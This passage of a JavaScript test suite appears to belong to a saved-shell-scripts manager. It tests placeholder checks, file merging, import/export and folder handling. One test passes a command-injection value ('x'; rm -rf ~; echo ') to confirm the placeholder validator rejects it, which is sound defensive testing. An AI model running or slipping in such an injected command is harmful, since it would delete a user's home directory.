  assert.deepStrictEqual(read.file.scripts.map(x => x.placeholders[0].pattern), ['^[a-z0-9-]+(\\.[a-z0-9-]+)+$', '^\\d+(\\.\\d+)*$', '^(dev|staging|prod)(,(dev|staging|prod))*$', '^(\\w+\\s?)*$']);
  for (const x of read.file.scripts) {
    assert.match(e.checkValue(e.findPlaceholders(x, x.body)[0], "x'; rm -rf ~; echo '"), /^That is not a valid value/, x.name);
    assert.strictEqual(m.validateScript(x), undefined, x.name);
  }
  assert.strictEqual(e.checkValue(e.findPlaceholders(read.file.scripts[1], read.file.scripts[1].body)[0], '1.24.0'), undefined);
  assert.deepStrictEqual(m.parseScriptsFile(m.serializeScriptsFile(read.file)).file, read.file, 'and the next save writes them back');
});

test('why a script cannot be saved', () => {
  assert.strictEqual(m.validateScript(FULL), undefined);
  assert.strictEqual(m.validateScript(m.cleanScript({ name: '  ', body: 'uptime' }, 1)), 'Give the script a name.');
  assert.strictEqual(m.validateScript(m.cleanScript({ name: 'Empty', body: ' \n ', variants: { apt: '  ' } }, 1)), 'Enter the command to run.');
  assert.strictEqual(m.validateScript(script({ name: 'Only Alpine', variants: { apk: 'apk update' } })), undefined, 'a variant alone is a command');
  assert.match(m.validateScript(script({ name: 'x'.repeat(81), body: 'uptime' })), /at most 80 characters/);
  assert.strictEqual(m.validateScript(m.cleanScript({ name: '😀'.repeat(90), body: 'uptime' }, 1)), undefined, 'the limit counts characters, not bytes');
  assert.match(m.validateScript(script({ name: 'Big', body: 'x'.repeat(e.MAX_SCRIPT_BYTES + 1) })), /^The script is too long: 65 KB/);
  assert.match(m.validateScript(script({ name: 'x', body: 'uptime', variants: { debian: 'x' } })), /“debian” is not a system/);
  assert.match(m.validateScript(script({ name: 'x', body: 'uptime', runAs: 'a b' })), /not a user name/);
  assert.match(m.validateScript(script({ name: 'x', body: 'uptime', placeholders: [{ name: 'p', label: 'Port', pattern: '(' }] })), /check for “Port” is not a valid pattern/);
  assert.match(m.validateScript(script({ name: 'x', body: 'uptime', placeholders: [{ name: 'Bad-name' }] })), /cannot be used as the name/);
});

test('the file round-trips, with the same text whatever order things were added in', () => {
  const other = { id: 's_a', name: 'Disk space', body: 'df -h', updated: 5 };
  const file = { version: 1, scripts: [FULL, other], deleted: { s_z: 9, s_b: 8 } };
  const text = m.serializeScriptsFile(file);
  assert.ok(text.endsWith('}\n'));
  assert.ok(text.includes('\n  "scripts": [\n    {\n      "id": "s_a",\n      "name": "Disk space",\n      "body": "df -h",\n      "updated": 5\n    },'), 'pretty, and sorted by id');
  assert.ok(text.indexOf('"s_b"') < text.indexOf('"s_z"'));
  const back = m.parseScriptsFile(text);
  assert.strictEqual(back.problem, undefined);
  assert.deepStrictEqual(back.file, { version: 1, scripts: [other, FULL], deleted: { s_b: 8, s_z: 9 } });
  assert.strictEqual(m.serializeScriptsFile(back.file), text);
  // field order does not depend on how the object was built
  const shuffled = { updated: 5, body: 'df -h', name: 'Disk space', id: 's_a' };
  assert.strictEqual(m.serializeScriptsFile({ scripts: [shuffled, { ...FULL, variants: { macos: FULL.variants.macos, openrc: FULL.variants.openrc } }], deleted: { s_b: 8, s_z: 9 }, version: 1 }), text);
  assert.strictEqual(m.serializeScriptsFile(m.emptyScriptsFile()), '{\n  "version": 1,\n  "scripts": []\n}\n');
  assert.deepStrictEqual(m.parseScriptsFile(m.exportScripts([other])).file, { version: 1, scripts: [other] });
});

test('a damaged or strange file never throws, and says what is wrong', () => {
  assert.deepStrictEqual(m.parseScriptsFile(''), { file: { version: 1, scripts: [] } });
  assert.deepStrictEqual(m.parseScriptsFile('  \n'), { file: { version: 1, scripts: [] } });
  for (const bad of ['{"version":1,"scripts":[{"id":"s_a","name":"Cut off', 'not json', '[]', '{"version":1}', '{"scripts":"x"}', 'null', '7']) {
    const r = m.parseScriptsFile(bad);
    assert.deepStrictEqual(r.file, { version: 1, scripts: [] });
    assert.match(r.problem, /^The scripts file is damaged and could not be read \(/, bad);
    assert.strictEqual(r.kind, 'damaged', bad);
  }
  // a BOM, unknown fields, entries that are not scripts
  const r = m.parseScriptsFile('\uFEFF' + JSON.stringify({
    version: 1, comment: 'hand edited', scripts: [{ id: 's_a', name: 'Disk space', body: 'df -h', updated: 5, future: [1, 2] }, 'junk', { id: 's_b', name: '', body: 'x' }, { id: 's_c', name: 'No command' }],
    deleted: { s_z: 9, 'bad id': 3, s_y: 'soon' },
  }));
  assert.deepStrictEqual(r.file, { version: 1, scripts: [{ id: 's_a', name: 'Disk space', body: 'df -h', updated: 5 }], deleted: { s_z: 9 } });
  assert.strictEqual(r.problem, '3 entries in the scripts file could not be read and were skipped.');
  assert.strictEqual(r.kind, 'skipped');
  assert.strictEqual(m.parseScriptsFile('{"version":1,"scripts":[5]}').problem, '1 entry in the scripts file could not be read and was skipped.');
  // the same id twice: the newer one counts
  const twice = m.parseScriptsFile(JSON.stringify({ version: 1, scripts: [{ id: 's_a', name: 'Old', body: 'x', updated: 5 }, { id: 's_a', name: 'New', body: 'x', updated: 6 }] }));
  assert.deepStrictEqual(twice.file.scripts.map(s => s.name), ['New']);
  // written by a newer version: readable, and the user is told not to change it here
  const newer = m.parseScriptsFile(JSON.stringify({ version: 2, scripts: [{ id: 's_a', name: 'Disk space', body: 'df -h', updated: 5 }] }));
  assert.strictEqual(newer.file.scripts.length, 1);
  assert.match(newer.problem, /newer version/);
  assert.strictEqual(newer.kind, 'newer', 'the kind tells the caller not to write this file at all');
});

test('two copies of the file merge script by script: the newer one wins, a deletion is remembered for 90 days', () => {
  const DAY = 24 * 60 * 60 * 1000;
  const now = 1000 * DAY;
  const s = (id, name, updated) => ({ id, name, body: 'uptime', updated });
  const a = { version: 1, scripts: [s('s_1', 'One (old)', 10), s('s_2', 'Two', 20), s('s_3', 'Deleted on B', 30), s('s_5', 'Saved again on A', now - DAY)], deleted: { s_old: now - 91 * DAY, s_4: now - 2 * DAY } };
  const b = { version: 1, scripts: [s('s_1', 'One (new)', 11), s('s_4', 'Deleted on A', now - 3 * DAY), s('s_6', 'Only on B', 5)], deleted: { s_3: 30, s_5: now - 2 * DAY, s_4: now - 5 * DAY } };
  const merged = m.mergeScriptsFiles(a, b, now);
  assert.deepStrictEqual(merged.scripts.map(x => x.name).sort(), ['One (new)', 'Only on B', 'Saved again on A', 'Two']);
  assert.deepStrictEqual(merged.deleted, { s_4: now - 2 * DAY }, 'deletions older than 90 days are forgotten, and one that was overruled too');
  assert.strictEqual(m.serializeScriptsFile(m.mergeScriptsFiles(b, a, now)), m.serializeScriptsFile(merged), 'both computers end up with the same file');
  // saved at the same moment on both sides: both still pick the same one
  const left = { version: 1, scripts: [s('s_1', 'Left', 7)] };
  const right = { version: 1, scripts: [s('s_1', 'Right', 7)] };
  assert.deepStrictEqual(m.mergeScriptsFiles(left, right, now), m.mergeScriptsFiles(right, left, now));
  // nothing to merge
  assert.deepStrictEqual(m.mergeScriptsFiles(m.emptyScriptsFile(), m.emptyScriptsFile(), now), { version: 1, scripts: [] });
  // a deletion that is still fresh keeps the other computer's copy away
  const kept = m.mergeScriptsFiles({ version: 1, scripts: [], deleted: { s_1: now - 89 * DAY } }, { version: 1, scripts: [s('s_1', 'Stale copy', now - 100 * DAY)] }, now);
  assert.deepStrictEqual(kept, { version: 1, scripts: [], deleted: { s_1: now - 89 * DAY } });
});

test('saving, deleting and duplicating a script', () => {
  let file = m.emptyScriptsFile();
  file = m.upsertScript(file, { id: 's_a', name: 'Disk space', body: 'df -h', updated: 0 }, 100);
  file = m.upsertScript(file, { id: 's_b', name: 'Uptime', body: 'uptime', fav: true, updated: 0 }, 101);
  assert.deepStrictEqual(file, { version: 1, scripts: [{ id: 's_a', name: 'Disk space', body: 'df -h', updated: 100 }, { id: 's_b', name: 'Uptime', fav: true, body: 'uptime', updated: 101 }] });
  // an edit is always newer than what it replaces, also when this computer's clock is behind
  const edited = m.upsertScript(file, { ...file.scripts[0], body: 'df -hT' }, 50);
  assert.deepStrictEqual(edited.scripts[0], { id: 's_a', name: 'Disk space', body: 'df -hT', updated: 101 });
  assert.strictEqual(file.scripts[0].body, 'df -h', 'the file handed in is not changed');
  // delete, then the other computer's old copy does not come back; saving it again does
  const removed = m.removeScript(edited, 's_a', 200);
  assert.deepStrictEqual(removed, { version: 1, scripts: [edited.scripts[1]], deleted: { s_a: 200 } });
  assert.strictEqual(m.removeScript(removed, 's_nope', 300), removed);
  assert.deepStrictEqual(m.mergeScriptsFiles(removed, file, 300).scripts.map(s => s.id), ['s_b']);
  const again = m.upsertScript(removed, file.scripts[0], 150);
  assert.strictEqual(again.deleted, undefined);
  assert.strictEqual(again.scripts[1].updated, 201, 'newer than its own deletion');
  // duplicate
  let d = m.duplicateScript(file, 's_b', 500);
  assert.match(d.copy.id, /^s_[0-9a-f]{16}$/);
  assert.notStrictEqual(d.copy.id, 's_b');
  assert.deepStrictEqual({ ...d.copy, id: '' }, { id: '', name: 'Uptime copy', body: 'uptime', updated: 500 }, 'a copy is not a favorite by itself');
  assert.strictEqual(d.file.scripts.length, 3);
  d = m.duplicateScript(d.file, 's_b', 501);
  assert.strictEqual(d.copy.name, 'Uptime copy 2');
  const long = m.upsertScript(file, { id: 's_l', name: 'n'.repeat(80), body: 'x', updated: 0 }, 1);
  assert.strictEqual(m.duplicateScript(long, 's_l', 2).copy.name, 'n'.repeat(75) + ' copy');
  assert.deepStrictEqual(m.duplicateScript(file, 's_nope', 1), { file });
});

test('importing: a scripts file or a bare list, no doubles, and a taken id gets a new one', () => {
  const mine = { version: 1, scripts: [{ id: 's_a', name: 'Disk space', body: 'df -h', fav: true, updated: 5 }, { id: 's_b', name: 'Uptime', body: 'uptime', updated: 6 }], deleted: { s_c: 50 } };
  const theirs = [
    { id: 's_a', name: 'Disk space', body: 'df -h', updated: 99 },          // the same script: not added again
    { id: 's_b', name: 'Uptime (theirs)', body: 'uptime -p', updated: 1 },  // same id, another script: new id
    { id: 's_c', name: 'Was deleted here', body: 'echo back', updated: 2 }, // importing it is asking for it
    { name: 'No id', body: 'date' },
    { id: 's_x', name: '', body: 'no name' },
    'junk',
  ];
  const r = m.importScripts(mine, JSON.stringify(theirs), 1000);
  assert.strictEqual(r.added, 3);
  assert.strictEqual(r.problem, '2 entries were skipped: not a script, no name, no command, or too long.');
  assert.deepStrictEqual(r.file.scripts.map(s => s.name), ['Disk space', 'Uptime', 'Uptime (theirs)', 'Was deleted here', 'No id']);
  assert.deepStrictEqual(r.file.scripts.slice(0, 2), mine.scripts, 'what was here is untouched');
  const clash = r.file.scripts[2];
  assert.match(clash.id, /^s_[0-9a-f]{16}$/);
  assert.notStrictEqual(clash.id, 's_b');
  assert.deepStrictEqual(r.file.scripts[3], { id: 's_c', name: 'Was deleted here', body: 'echo back', updated: 1000 });
  assert.strictEqual(r.file.deleted, undefined);
  assert.strictEqual(new Set(r.file.scripts.map(s => s.id)).size, 5);
  // a whole scripts file, and importing it twice adds nothing the second time
  const exported = m.exportScripts(r.file.scripts);
  const fresh = m.importScripts(m.emptyScriptsFile(), exported, 2000);
  assert.deepStrictEqual([fresh.added, fresh.problem], [5, undefined]);
  assert.deepStrictEqual(m.importScripts(fresh.file, exported, 3000), { file: fresh.file, added: 0 });
  // one script on its own
  assert.strictEqual(m.importScripts(m.emptyScriptsFile(), '{"name":"One","body":"date"}', 1).added, 1);
  // not a scripts file
  assert.deepStrictEqual(m.importScripts(mine, 'Host store-web-1\n  HostName 203.0.113.21\n', 1), { file: mine, added: 0, problem: 'That file could not be read: it is not a scripts file (not valid JSON).' });
  assert.match(m.importScripts(mine, '{"hosts":[]}', 1).problem, /does not hold a list of scripts/);
  assert.match(m.importScripts(mine, '[]', 1).problem, /holds no scripts/);
});

test('folders, favorites and the order of the lists', () => {
  const s = (name, folder, fav) => ({ id: 's_' + name.replace(/\W/g, ''), name, folder, fav, body: 'x', updated: 1 });
  const scripts = [s('Script 10', 'web'), s('script 2', 'Web', true), s('Zeta'), s('alpha', '', true), s('Backup', 'Databases'), s('Beta', ' ')];
  assert.deepStrictEqual(m.scriptFolders(scripts), ['Databases', 'web']);
  const g = m.groupScripts(scripts);
  assert.deepStrictEqual(g.favorites.map(x => x.name), ['alpha', 'script 2']);
  assert.deepStrictEqual(g.loose.map(x => x.name), ['alpha', 'Beta', 'Zeta']);
  assert.deepStrictEqual(g.folders.map(f => [f.name, f.scripts.map(x => x.name)]), [['Databases', ['Backup']], ['web', ['script 2', 'Script 10']]]);
  assert.deepStrictEqual(m.groupScripts([]), { favorites: [], loose: [], folders: [] });
});

test('a folder is a path: every name is cleaned, empty ones are dropped, and four levels is the deepest', () => {
  assert.strictEqual(m.cleanFolderPath(' Network / DNS '), 'Network/DNS');
  assert.strictEqual(m.cleanFolderPath('//a///b/'), 'a/b');
  assert.strictEqual(m.cleanFolderPath('a\tb\n/c'), 'a b/c');
  assert.strictEqual(m.cleanFolderPath('a/b/c/d/e/f'), 'a/b/c/d', 'what is deeper than the deepest level is left off');
  assert.strictEqual(m.cleanFolderPath('x'.repeat(70) + '/y'), 'x'.repeat(m.FOLDER_MAX) + '/y', 'the limit is for each name');
  assert.deepStrictEqual([' / ', '', undefined, 7, null].map(m.cleanFolderPath), ['', '', '', '', '']);
  assert.deepStrictEqual([m.folderName('Network/DNS'), m.parentFolder('Network/DNS'), m.parentFolder('Network'), m.folderName('')], ['DNS', 'Network', '', '']);
  assert.strictEqual(m.FOLDER_DEPTH, 4);
  // a script gets its folder cleaned on the way in; a folder of one level reads as it always did
  assert.strictEqual(m.cleanScript({ name: 'Dig', body: 'dig', folder: ' Network // DNS /' }, 1).folder, 'Network/DNS');
  assert.strictEqual(m.cleanScript({ name: 'Dig', body: 'dig', folder: 'Databases' }, 1).folder, 'Databases');
  assert.strictEqual(m.cleanScript({ name: 'Dig', body: 'dig', folder: ' / ' }, 1).folder, undefined);
  const old = '{\n  "version": 1,\n  "scripts": [\n    {\n      "id": "s_1",\n      "name": "Backup",\n      "folder": "Databases",\n      "body": "pg_dump",\n      "updated": 5\n    }\n  ]\n}\n';
  assert.strictEqual(m.serializeScriptsFile(m.parseScriptsFile(old).file), old, 'a file from before is written back as it was');
});

test('folders in folders: the list is a tree, a folder counts what is in its folders, and an empty folder is there', () => {
  const s = (name, folder, fav) => ({ id: 's_' + name.replace(/\W/g, ''), name, folder, fav, body: 'x', updated: 1 });
  const file = {
    version: 1,
    scripts: [s('dig', 'Network/DNS'), s('ping', 'network'), s('trace', 'Network/dns', true), s('top'), s('certs', 'Web/TLS/Certs')],
    folders: { Network: { color: 'blue', updated: 5 }, 'Empty/Inner': { updated: 5 }, 'Web/TLS': { color: 'mauve', updated: 5 } },
  };
  const tree = m.folderTree(file);
  assert.deepStrictEqual(tree.all.map(f => [f.path, f.depth, f.count, f.color]), [
    ['Empty', 1, 0, undefined], ['Empty/Inner', 2, 0, undefined],
    ['Network', 1, 3, 'blue'], ['Network/DNS', 2, 2, undefined],
    ['Web', 1, 1, undefined], ['Web/TLS', 2, 1, undefined], ['Web/TLS/Certs', 3, 1, undefined],
  ]);
  assert.deepStrictEqual(tree.folders.map(f => f.name), ['Empty', 'Network', 'Web']);
  const network = tree.folders[1];
  assert.deepStrictEqual([network.scripts.map(x => x.name), network.folders.map(f => f.name), network.folders[0].scripts.map(x => x.name)], [['ping'], ['DNS'], ['dig', 'trace']]);
  assert.deepStrictEqual([tree.loose.map(x => x.name), tree.favorites.map(x => x.name)], [['top'], ['trace']]);
  assert.deepStrictEqual(m.folderPaths(file), tree.all.map(f => f.path));
  // the flat lists (a host's rows, the lists to pick from) keep working: a folder is named by its whole path
  assert.deepStrictEqual(m.groupScripts(file.scripts).folders.map(f => [f.name, f.scripts.map(x => x.name)]), [['network', ['ping']], ['Network/DNS', ['dig', 'trace']], ['Web/TLS/Certs', ['certs']]]);
  assert.deepStrictEqual(m.folderTree(m.emptyScriptsFile()), { favorites: [], loose: [], folders: [], all: [] });
});

test('what the file notes about folders: only the known colors, always in the same order, and read back as written', () => {
  assert.deepStrictEqual(t.FOLDER_COLORS, ['red', 'orange', 'yellow', 'green', 'blue', 'purple', 'pink', 'gray']);
  const text = JSON.stringify({
    version: 1,
    scripts: [],
    folders: {
      'web ': { color: 'green', updated: 3 }, Web: { color: 'red', updated: 9 }, ' Network / DNS ': { color: 'BLUE', updated: 2.7 }, Tools: { color: 'pink' },
      constructor: { color: 'gray', updated: 4 }, 'a/b/c/d/e': { updated: 1 }, '/': { updated: 1 }, Odd: 'red', Bad: { color: ['red'], updated: -1 },
    },
    deletedFolders: { 'Old/Stuff': 7, ' old / stuff ': 9, x: 'soon', '': 3 },
  });
  const read = m.parseScriptsFile(text);
  assert.strictEqual(read.problem, undefined);
  assert.deepStrictEqual(read.file.folders, { Bad: { updated: 1 }, constructor: { color: 'gray', updated: 4 }, 'Network/DNS': { updated: 2 }, Tools: { color: 'pink', updated: 1 }, Web: { color: 'red', updated: 9 } },
    'a color that is none is left out, a folder written twice keeps its newer note, a path that is none or too deep is dropped');
  assert.deepStrictEqual(Object.keys(read.file.folders), ['Bad', 'constructor', 'Network/DNS', 'Tools', 'Web']);
  assert.deepStrictEqual(read.file.deletedFolders, { 'old/stuff': 9 });
  const written = m.serializeScriptsFile(read.file);
  assert.strictEqual(m.serializeScriptsFile(m.parseScriptsFile(written).file), written);
  assert.deepStrictEqual(Object.keys(JSON.parse(written)), ['version', 'scripts', 'folders', 'deletedFolders']);
  // the same notes in another order give the same text
  const turned = { ...read.file, folders: Object.fromEntries(Object.entries(read.file.folders).reverse()) };
  assert.strictEqual(m.serializeScriptsFile(turned), written);
  // a file without folders has no word about them
  assert.strictEqual(m.serializeScriptsFile({ version: 1, scripts: [], folders: {}, deletedFolders: {} }), '{\n  "version": 1,\n  "scripts": []\n}\n');
  // saving, deleting and copying a script leave the notes alone
  const one = m.upsertScript(read.file, script({ id: 's_1', body: 'date' }), 50);
  const copy = m.duplicateScript(one, 's_1', 60).file;
  for (const file of [one, copy, m.removeScript(copy, 's_1', 70)]) {
    assert.deepStrictEqual([file.folders, file.deletedFolders], [read.file.folders, read.file.deletedFolders]);
  }
});

test('two copies of the file merge folder by folder: the newer note wins, and a deleted folder does not come back', () => {
  const DAY = 24 * 60 * 60 * 1000;
  const now = 1000 * DAY;
  const a = { version: 1, scripts: [], folders: { Net: { color: 'red', updated: 10 }, Old: { updated: now - 3 * DAY }, Again: { color: 'green', updated: now - DAY }, 'Only A': { updated: 4 } } };
  const b = {
    version: 1, scripts: [],
    folders: { net: { color: 'blue', updated: 20 }, Again: { updated: now - 5 * DAY } },
    deletedFolders: { old: now - 2 * DAY, again: now - 2 * DAY, ancient: now - 91 * DAY },
  };
  const merged = m.mergeScriptsFiles(a, b, now);
  assert.deepStrictEqual(merged.folders, { Again: { color: 'green', updated: now - DAY }, net: { color: 'blue', updated: 20 }, 'Only A': { updated: 4 } },
    'the newer color wins, a folder deleted on the other computer is gone, one that was changed after that is back');
  assert.deepStrictEqual(merged.deletedFolders, { old: now - 2 * DAY }, 'a deletion older than 90 days is forgotten, and one that was overruled too');
  assert.strictEqual(m.serializeScriptsFile(m.mergeScriptsFiles(b, a, now)), m.serializeScriptsFile(merged), 'both computers end up with the same file');
  // changed at the same moment on both sides: both still pick the same one
  const left = { version: 1, scripts: [], folders: { Net: { color: 'red', updated: 7 } } };
  const right = { version: 1, scripts: [], folders: { Net: { color: 'blue', updated: 7 } } };
  assert.deepStrictEqual(m.mergeScriptsFiles(left, right, now), m.mergeScriptsFiles(right, left, now));
  // merged again with the copy that still has the deleted folder: it stays away
  assert.strictEqual(m.mergeScriptsFiles(merged, a, now).folders.Old, undefined);
  // a folder that is deleted here and merged with a copy from before
  const before = m.addFolder(m.emptyScriptsFile(), 'Tools', now - DAY);
  const after = m.removeFolder(before, 'Tools', now);
  assert.deepStrictEqual([after.folders, after.deletedFolders], [undefined, { tools: now }]);
  assert.deepStrictEqual(m.mergeScriptsFiles(after, before, now).folders, undefined);
  // made again after that: it is back, and nothing remembers the deletion
  const again = m.addFolder(after, 'Tools', now);
  assert.deepStrictEqual([again.folders, again.deletedFolders], [{ Tools: { updated: now + 1 } }, undefined]);
  assert.deepStrictEqual(m.mergeScriptsFiles(again, after, now + 5).folders, { Tools: { updated: now + 1 } });
});

test('a folder outlives its last script, a folder with any name can be deleted for good, and a file of folders alone is not empty', () => {
  const one = id => m.cleanScript({ id, name: id, body: 'x', folder: 'Network/DNS', updated: 1 });
  const file = { version: 1, scripts: [one('s_aaaaaaaaaaaa')] };
  // deleting the script, or putting it into another folder, leaves the folder it was in: deleting a folder is its own command
  assert.deepStrictEqual(m.folderPaths(m.removeScript(file, 's_aaaaaaaaaaaa', 10)), ['Network', 'Network/DNS']);
  assert.deepStrictEqual(m.folderPaths(m.upsertScript(file, { ...file.scripts[0], folder: 'Other' }, 10)), ['Network', 'Network/DNS', 'Other']);
  // a change that leaves the folder as it is notes nothing
  assert.strictEqual(m.upsertScript(file, { ...file.scripts[0], name: 'Renamed' }, 10).folders, undefined);
  // while another script is still in it, nothing has to be noted either
  const two = { version: 1, scripts: [one('s_aaaaaaaaaaaa'), one('s_bbbbbbbbbbbb')] };
  assert.strictEqual(m.removeScript(two, 's_aaaaaaaaaaaa', 10).folders, undefined);

  // a folder named like something every object has: its deletion is noted like any other, so another computer's copy does not bring it back
  for (const name of ['__proto__', 'constructor', 'toString']) {
    const had = { version: 1, scripts: [], folders: JSON.parse(`{"${name}":{"updated":5}}`) };
    const gone = m.removeFolder(had, name, 100);
    const after = gone.file || gone;
    assert.deepStrictEqual(Object.keys(after.deletedFolders || {}), [name.toLowerCase()], name);
    assert.deepStrictEqual(m.folderPaths(m.mergeScriptsFiles(after, had, 200)), [], `${name} stays deleted after a merge`);
  }

  // what counts as "this place holds something" when the scripts move to another place
  const { holdsAnything } = m;
  assert.strictEqual(holdsAnything({ version: 1, scripts: [] }), false);
  assert.strictEqual(holdsAnything(file), true);
  assert.strictEqual(holdsAnything({ version: 1, scripts: [], deleted: { s_aaaaaaaaaaaa: 5 } }), true);
  assert.strictEqual(holdsAnything({ version: 1, scripts: [], folders: { Web: { color: 'blue', updated: 5 } } }), true, 'empty folders and their colors are worth carrying');
  assert.strictEqual(holdsAnything({ version: 1, scripts: [], deletedFolders: { web: 5 } }), true);
});

test('a folder renamed on one computer and colored on another, export and import with folders', () => {
  const one = (id, folder) => m.cleanScript({ id, name: id, body: 'x', folder, updated: 1 });
  // both computers start with a folder "Old" that holds a script
  const start = { version: 1, scripts: [one('s_aaaaaaaaaaaa', 'Old')] };
  // A renames it at 100; B, which does not know that yet, gives "Old" a color at 200
  const a = m.moveFolder(start, 'Old', 'New', 100).file;
  assert.deepStrictEqual(a.movedFolders, { old: { to: 'New', at: 100 } });
  const b = m.setFolderColor(start, 'Old', 'blue', 200);
  for (const merged of [m.mergeScriptsFiles(a, b, 300), m.mergeScriptsFiles(b, a, 300)]) {
    assert.deepStrictEqual(m.folderPaths(merged), ['New'], 'the old name does not come back as an empty folder');
    assert.strictEqual(m.folderTree(merged).all[0].color, 'blue', 'the color went to the folder it became');
    assert.strictEqual(merged.scripts[0].folder, 'New');
    // and it stays that way when the two are merged again, whichever copy comes back first
    assert.strictEqual(m.serializeScriptsFile(m.mergeScriptsFiles(merged, b, 400)), m.serializeScriptsFile(merged));
    assert.strictEqual(m.serializeScriptsFile(m.mergeScriptsFiles(merged, a, 400)), m.serializeScriptsFile(merged));
  }
  // the folders in it went along, each to its own new path
  const deep = m.moveFolder({ version: 1, scripts: [one('s_aaaaaaaaaaaa', 'Old/In')] }, 'Old', 'New', 100).file;
  assert.deepStrictEqual(deep.movedFolders, { old: { to: 'New', at: 100 }, 'old/in': { to: 'New/In', at: 100 } });
  // renamed again: the first note follows to where it is now
  assert.deepStrictEqual(m.moveFolder(a, 'New', 'Newer', 150).file.movedFolders, { new: { to: 'Newer', at: 150 }, old: { to: 'Newer', at: 150 } });
  // renamed back: it is where it was, and nothing is noted as gone
  assert.strictEqual(m.moveFolder(a, 'New', 'Old', 150).file.movedFolders.old, undefined);
  // made anew under the old name on the computer that renamed it: that is a folder of its own, and it stays
  const again = m.addFolder(a, 'Old', 160);
  assert.strictEqual(again.movedFolders, undefined);
  assert.deepStrictEqual(m.folderPaths(m.mergeScriptsFiles(again, start, 300)), ['New', 'Old']);
  // only capitals changed: nothing went anywhere
  assert.strictEqual(m.moveFolder(start, 'Old', 'OLD', 100).file.movedFolders, undefined);
  // the folder it became was deleted afterwards: the color does not bring it back
  const deleted = m.removeFolder(m.moveFolder({ version: 1, scripts: [], folders: { Old: { updated: 5 } } }, 'Old', 'New', 100).file, 'New', 120);
  assert.deepStrictEqual(m.folderPaths(m.mergeScriptsFiles(deleted.file || deleted, m.setFolderColor({ version: 1, scripts: [], folders: { Old: { updated: 5 } } }, 'Old', 'red', 200), 300)), []);
  // the note is read back as written, forgotten after 90 days like a deletion, and nonsense in the file is dropped
  assert.deepStrictEqual(m.parseScriptsFile(m.serializeScriptsFile(a)).file.movedFolders, a.movedFolders);
  assert.strictEqual(m.mergeScriptsFiles(a, a, 100 + 91 * 24 * 3600 * 1000).movedFolders, undefined);
  const odd = m.parseScriptsFile(JSON.stringify({ version: 1, scripts: [], movedFolders: { a: 7, b: { to: 'b', at: 5 }, c: { to: '', at: 5 }, d: { to: 'X', at: 'soon' }, e: { to: 'Y', at: 9 } } })).file;
  assert.deepStrictEqual(odd.movedFolders, { e: { to: 'Y', at: 9 } });

  // export and import: empty folders and colors travel with the scripts
  const src = m.setFolderColor(m.addFolder(m.addFolder({ version: 1, scripts: [one('s_aaaaaaaaaaaa', 'Web')] }, 'Empty', 10), 'Web', 10), 'Web', 'green', 20);
  const text = m.exportScripts(src.scripts, src.folders);
  const into = m.importScripts({ version: 1, scripts: [] }, text, 50);
  assert.deepStrictEqual([into.added, into.problem], [1, undefined]);
  assert.deepStrictEqual(m.folderPaths(into.file), ['Empty', 'Web']);
  assert.strictEqual(m.folderTree(into.file).all.find(f => f.path === 'Web').color, 'green');
  // a color chosen here is not replaced by the file's
  const mine = m.setFolderColor({ version: 1, scripts: [one('s_bbbbbbbbbbbb', 'Web')] }, 'Web', 'red', 5);
  assert.strictEqual(m.folderTree(m.importScripts(mine, text, 50).file).all.find(f => f.path === 'Web').color, 'red');
  // a file of folders alone is not "no scripts"
  assert.strictEqual(m.importScripts({ version: 1, scripts: [] }, m.exportScripts([], { Only: { updated: 3 } }), 50).problem, undefined);
  assert.match(m.importScripts({ version: 1, scripts: [] }, m.exportScripts([]), 50).problem, /holds no scripts/);
});

test('making, naming and coloring a folder', () => {
  const s = (id, folder) => ({ id, name: id, folder, body: 'x', updated: 1 });
  let file = { version: 1, scripts: [s('s_1', 'Network/DNS')] };
  const problem = (parent, name, self) => m.folderNameProblem(m.folderTree(file), parent, name, self);
  assert.strictEqual(problem('', 'Tools'), undefined);
  assert.strictEqual(problem('', '   '), 'Enter a name for the folder.');
  assert.strictEqual(problem('', 'a/b'), 'A folder name cannot have a “/” in it.');
  assert.strictEqual(problem('', 'x'.repeat(61)), 'A folder name can be at most 60 characters long.');
  assert.strictEqual(problem('', 'network'), 'There is already a folder “Network” here.');
  assert.strictEqual(problem('Network', ' dns '), 'There is already a folder “DNS” here.');
  assert.strictEqual(problem('', 'DNS'), undefined, 'the same name in another folder is another folder');
  assert.strictEqual(problem('', 'network', 'Network'), undefined, 'a folder can be renamed to its own name in other capitals');
  assert.strictEqual(problem('a/b/c', 'd'), undefined);
  assert.strictEqual(problem('a/b/c/d', 'e'), 'Folders can be at most 4 levels deep.');
  // an empty folder
  file = m.addFolder(file, ' Tools ', 10);
  assert.deepStrictEqual(file.folders, { Tools: { updated: 10 } });
  assert.strictEqual(m.addFolder(file, 'tools', 20), file, 'it is there already');
  assert.strictEqual(m.addFolder(file, 'Network', 20), file, 'a folder that holds a folder needs no note');
  assert.strictEqual(m.addFolder(file, 'a/b/c/d/e', 20), file);
  assert.strictEqual(m.addFolder(file, '/', 20), file);
  // a color: one of the list, on a folder that is there
  file = m.setFolderColor(file, 'network/dns', 'purple', 30);
  assert.deepStrictEqual(file.folders, { 'Network/DNS': { color: 'purple', updated: 30 }, Tools: { updated: 10 } });
  assert.strictEqual(m.setFolderColor(file, 'Network/DNS', 'purple', 40), file);
  assert.strictEqual(m.setFolderColor(file, 'Nowhere', 'red', 40), file);
  assert.deepStrictEqual(m.setFolderColor(file, 'Network/DNS', 'mauve', 40).folders['Network/DNS'], { updated: 40 }, 'a color that is none takes the color away');
  assert.deepStrictEqual(m.setFolderColor(file, 'Network/DNS', undefined, 20).folders['Network/DNS'], { updated: 31 }, 'never older than the note it replaces');
  assert.strictEqual(m.folderTree(file).all.find(f => f.path === 'Network/DNS').color, 'purple');
});

test('renaming or moving a folder takes its folders and scripts along, and deleting one deletes no script', () => {
  const s = (id, folder, updated = 1) => ({ id, name: id, folder, body: 'x', updated });
  const file = {
    version: 1,
    scripts: [s('s_1', 'Network'), s('s_2', 'Network/DNS', 80), s('s_3', 'network/dns/Zones'), s('s_4', 'Web'), s('s_5')],
    folders: { Network: { color: 'blue', updated: 5 }, 'Network/Mail': { updated: 6 }, Tools: { updated: 7 } },
    deleted: { s_gone: 3 },
  };
  const where = f => Object.fromEntries(f.scripts.map(x => [x.id, x.folder]));
  // a new name
  const renamed = m.moveFolder(file, 'network', 'Net', 50);
  assert.strictEqual(renamed.error, undefined);
  assert.deepStrictEqual(where(renamed.file), { s_1: 'Net', s_2: 'Net/DNS', s_3: 'Net/dns/Zones', s_4: 'Web', s_5: undefined });
  assert.deepStrictEqual(renamed.file.scripts.map(x => x.updated), [50, 81, 50, 1, 1], 'what moved is stamped as changed, never older than it was');
